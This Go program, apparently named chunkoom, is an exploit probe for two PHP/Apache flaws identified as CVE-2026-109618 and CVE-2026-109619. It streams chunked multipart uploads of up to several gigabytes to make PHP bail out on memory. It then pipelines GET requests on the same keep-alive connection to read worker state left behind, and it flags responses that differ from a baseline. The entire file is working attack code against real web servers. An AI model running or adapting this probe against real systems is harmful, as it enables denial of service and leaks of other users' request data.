// Command chunkoom pairs a producer that makes PHP bail out during input
// processing with a consumer on the same connection, pipelined so both reach one
// Apache worker before it can close. CVE-2026-109618 gives the bail-out, and
// CVE-2026-109619 lets the next request read the worker global it left behind, so
// a pair that answers differently than the baseline marks the exploitable shapes.
package main

import (
	"bufio"
	"crypto/tls"
	"flag"
	"fmt"
	"io"
	"net"
	"strconv"
	"strings"
	"time"
)

var (
	host      = flag.String("host", "", "host:port")
	from      = flag.Int64("from", 1<<30, "first total body size")
	to        = flag.Int64("to", 3<<30, "last total body size")
	factor    = flag.Int64("factor", 2, "size multiplier per step")
	chunk     = flag.Int("chunk", 1<<20, "chunk size in bytes")
	prog      = flag.Bool("progress", true, "include a PHP_SESSION_UPLOAD_PROGRESS field")
	session   = flag.String("sess", "chunkoom", "PHPSESSID value")
	consumers = flag.Int("consumers", 2, "consumer requests pipelined after the producer")
)

func dial() (net.Conn, *bufio.Reader, error) {
	c, err := tls.Dial("tcp", *host, &tls.Config{ServerName: strings.SplitN(*host, ":", 2)[0]})
	if err != nil {
		return nil, nil, err
	}
	return c, bufio.NewReaderSize(c, 1<<16), nil
}

func readOne(r *bufio.Reader) (string, int, error) {
	line, err := r.ReadString('\n')
	if err != nil {
		return "eof", 0, err
	}
	fields := strings.Fields(line)
	status := "eof"
	if len(fields) >= 2 {
		status = fields[1]
	}
	length := -1
	for {
		h, err := r.ReadString('\n')
		if err != nil {
			return status, 0, err
		}
		if h == "\r\n" || h == "\n" {
			break
		}
		if k, v, ok := strings.Cut(strings.TrimRight(h, "\r\n"), ":"); ok && strings.EqualFold(strings.TrimSpace(k), "Content-Length") {
			length, _ = strconv.Atoi(strings.TrimSpace(v))
		}
	}
	if length < 0 {
		return status, 0, nil
	}
	buf := make([]byte, length)
	n, err := io.ReadFull(r, buf)
	return status, n, err
}

func writeProducer(c net.Conn, total int64) error {
	bnd := "B"
	var head strings.Builder
	if *prog {
		head.WriteString("--" + bnd + "\r\nContent-Disposition: form-data; name=\"PHP_SESSION_UPLOAD_PROGRESS\"\r\n\r\nprogress\r\n")
	}
	head.WriteString("--" + bnd + "\r\nContent-Disposition: form-data; name=\"f0\"; filename=\"f0.dat\"\r\nContent-Type: application/octet-stream\r\n\r\n")
	hdr := head.String()
	req := fmt.Sprintf("POST /index.php HTTP/1.1\r\nHost: %s\r\nUser-Agent: chunkoom/1.0\r\nAccept: */*\r\nCookie: PHPSESSID=%s\r\nContent-Type: multipart/form-data; boundary=%s\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n", *host, *session, bnd)
	if _, err := io.WriteString(c, req); err != nil {
		return err
	}
	if _, err := io.WriteString(c, strconv.FormatInt(int64(len(hdr)), 16)+"\r\n"+hdr+"\r\n"); err != nil {
		return err
	}
	pad := strings.Repeat("a", *chunk)
	written := int64(0)
	for written < total {
		want := int64(*chunk)
		if written+want > total {
			want = total - written
		}
		if _, err := io.WriteString(c, strconv.FormatInt(want, 16)+"\r\n"+pad[:want]+"\r\n"); err != nil {
			return err
		}
		written += want
	}
	_, err := io.WriteString(c, "0\r\n\r\n")
	return err
}

func consumerReq() string {
	return "GET /index.php HTTP/1.1\r\nHost: " + *host + "\r\nUser-Agent: chunkoom/1.0\r\nAccept: */*\r\nCookie: PHPSESSID=" + *session + "\r\nConnection: keep-alive\r\n\r\n"
}

func main() {
	flag.Parse()
	if *host == "" {
		fmt.Println("chunkoom: -host is required")
		return
	}
	for total := *from; total <= *to; total *= *factor {
		c, r, err := dial()
		if err != nil {
			fmt.Printf("%-12d dial %v\n", total, err)
			continue
		}
		_ = c.SetWriteDeadline(time.Now().Add(120 * time.Second))
		// A body over the memory boundary makes PHP bail, and Apache stops
		// reading, so the write can fail while the bytes already accepted still
		// carry the pipelined consumers. Keep going and read what comes back.
		werr := writeProducer(c, total)
		if werr == nil {
			for i := 0; i < *consumers; i++ {
				if _, err := io.WriteString(c, consumerReq()); err != nil {
					werr = err
					break
				}
			}
		}
		st1, l1, e1 := readOne(r)
		out := fmt.Sprintf("%-12d prod %s %d", total, st1, l1)
		if e1 != nil {
			out += " prod-err:" + e1.Error()
		}
		for i := 1; i <= *consumers; i++ {
			st, l, e := readOne(r)
			if e != nil || st != "200" || l != 3431 {
				out += fmt.Sprintf(" ANOMALY#%d %s %d %v", i, st, l, e)
				break
			}
		}
		fmt.Println(out)
		c.Close()
	}
}
